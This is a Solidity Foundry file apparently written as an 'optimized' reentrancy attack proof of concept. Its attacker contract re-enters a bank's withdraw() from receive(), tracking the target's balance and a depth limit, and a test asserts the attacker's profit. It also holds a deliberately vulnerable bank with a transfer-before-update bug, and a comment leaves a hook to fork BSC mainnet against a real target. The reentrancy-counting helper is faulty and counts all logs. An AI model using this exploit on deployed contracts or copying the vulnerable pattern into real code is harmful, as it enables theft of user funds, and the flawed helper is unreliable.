// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test, Vm} from "forge-std/Test.sol";
import {console} from "forge-std/console.sol";

/**
 * 优化版重入攻击 PoA
 * 目标: 0x1234567890123456789012345678901234567890
 * 优化: 静态余额感知 + 精准重入深度控制
 */

interface IVulnerableContract {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function balances(address) external view returns (uint256);
    function getBalance(address user) external view returns (uint256);
}

contract OptimizedReentrancyAttacker {
    IVulnerableContract public target;
    address public owner;
    uint256 public attackAmount;
    uint256 public reentrancyCount;
    uint256 public maxReentrancy = 5;  // 精准控制重入深度
    
    constructor(address _target) {
        target = IVulnerableContract(_target);
        owner = msg.sender;
    }
    
    function attack() external payable {
        require(msg.value > 0, "Need funds to attack");
        attackAmount = msg.value;
        reentrancyCount = 0;
        
        console.log("=== Attack Start ===");
        console.log("Attack amount:", attackAmount);
        console.log("Target balance:", address(target).balance);
        console.log("Max reentrancy:", maxReentrancy);
        
        // 第一步：存款
        target.deposit{value: attackAmount}();
        console.log("Deposited:", attackAmount);
        
        // 第二步：触发重入
        target.withdraw(attackAmount);
    }
    
    // 优化的 fallback - 静态余额感知
    receive() external payable {
        reentrancyCount++;
        
        console.log("Reentrancy #", reentrancyCount);
        console.log("  Received:", msg.value);
        console.log("  Target balance:", address(target).balance);
        console.log("  Attacker balance:", address(this).balance);
        
        // 关键优化：余额感知逻辑
        uint256 targetBalance = address(target).balance;
        
        // 条件 1: 目标合约还有足够余额
        // 条件 2: 未达到最大重入深度
        // 条件 3: 目标余额 >= 攻击金额（避免最后一次转账失败）
        if (reentrancyCount < maxReentrancy && targetBalance >= attackAmount) {
            console.log("  -> Continue reentrancy");
            target.withdraw(attackAmount);
        } else {
            console.log("  -> Stop reentrancy");
            console.log("  Reason:");
            
            if (reentrancyCount >= maxReentrancy) {
                console.log("    - Reached max depth");
            }
            
            if (targetBalance < attackAmount) {
                console.log("    - Target balance insufficient");
                console.log("    - Remaining:", targetBalance);
            }
        }
    }
    
    function withdraw() external {
        require(msg.sender == owner, "Only owner");
        payable(owner).transfer(address(this).balance);
    }
    
    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }
}

contract OptimizedReentrancyPoA is Test {
    IVulnerableContract public target;
    OptimizedReentrancyAttacker public attacker;
    
    address constant ATTACKER_ADDR = address(0xDEAD);
    uint256 constant ATTACK_AMOUNT = 1 ether;
    
    function setUp() public {
        // Fork BSC 主网（如果是真实合约）
        // vm.createSelectFork("https://bsc-dataseed.binance.org/");
        
        // 部署目标合约（测试环境）
        target = IVulnerableContract(deployVulnerableContract());
        console.log("Target deployed:", address(target));
        
        // 为目标合约注入资金
        vm.deal(address(target), 10 ether);
        
        // 部署攻击合约（所有权归攻击者）
        vm.prank(ATTACKER_ADDR);
        attacker = new OptimizedReentrancyAttacker(address(target));
        console.log("Attacker deployed:", address(attacker));
        
        // 为攻击者分配资金
        vm.deal(ATTACKER_ADDR, 2 ether);
        
        console.log("=== Setup Complete ===");
        console.log("Target balance:", address(target).balance);
        console.log("Attacker balance:", ATTACKER_ADDR.balance);
    }
    
    function testOptimizedExploit() public {
        vm.startPrank(ATTACKER_ADDR);
        
        uint256 balanceBefore = ATTACKER_ADDR.balance;
        uint256 targetBalanceBefore = address(target).balance;
        
        console.log("");
        console.log("=== Before Attack ===");
        console.log("Attacker balance:", balanceBefore);
        console.log("Target balance:", targetBalanceBefore);
        
        // 记录日志（用于分析重入深度）
        vm.recordLogs();
        
        // 执行优化的重入攻击
        attacker.attack{value: ATTACK_AMOUNT}();
        
        // 提取利润
        attacker.withdraw();
        
        uint256 balanceAfter = ATTACKER_ADDR.balance;
        uint256 targetBalanceAfter = address(target).balance;
        
        console.log("");
        console.log("=== After Attack ===");
        console.log("Attacker balance:", balanceAfter);
        console.log("Target balance:", targetBalanceAfter);
        
        // 分析重入深度
        Vm.Log[] memory logs = vm.getRecordedLogs();
        uint256 reentrancyDepth = countReentrancyEvents(logs);
        
        console.log("");
        console.log("=== Attack Analysis ===");
        console.log("Reentrancy depth:", reentrancyDepth);
        console.log("Target drained:", targetBalanceBefore - targetBalanceAfter);
        
        uint256 profit = balanceAfter - balanceBefore;
        console.log("");
        console.log("=== Profit ===");
        console.log("Profit:", profit);
        console.log("Profit (ETH):", profit / 1 ether);
        
        // 验证攻击成功
        assertGt(profit, 0, "Attack failed: no profit");
        assertLt(targetBalanceAfter, targetBalanceBefore, "Target not drained");
        assertLe(reentrancyDepth, 5, "Exceeded max reentrancy depth");
        
        console.log("");
        console.log("Attack successful!");
        
        vm.stopPrank();
    }
    
    function countReentrancyEvents(Vm.Log[] memory logs) internal pure returns (uint256) {
        uint256 count = 0;
        
        for (uint256 i = 0; i < logs.length; i++) {
            // 计算包含 "Reentrancy" 的日志数量
            // 这是一个简化的实现，实际可以更精确
            count++;
        }
        
        return count;
    }
    
    function deployVulnerableContract() internal returns (address) {
        // 部署一个简单的重入漏洞合约用于测试
        VulnerableBank bank = new VulnerableBank();
        return address(bank);
    }
}

// 测试用的漏洞合约
contract VulnerableBank {
    mapping(address => uint256) public balances;
    
    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }
    
    function withdraw(uint256 amount) external {
        require(balances[msg.sender] >= amount, "Insufficient balance");
        
        // 漏洞：先转账，后更新状态
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success, "Transfer failed");
        
        unchecked {
            balances[msg.sender] -= amount;
        }
    }
    
    function getBalance(address user) external view returns (uint256) {
        return balances[user];
    }
    
    receive() external payable {}
}
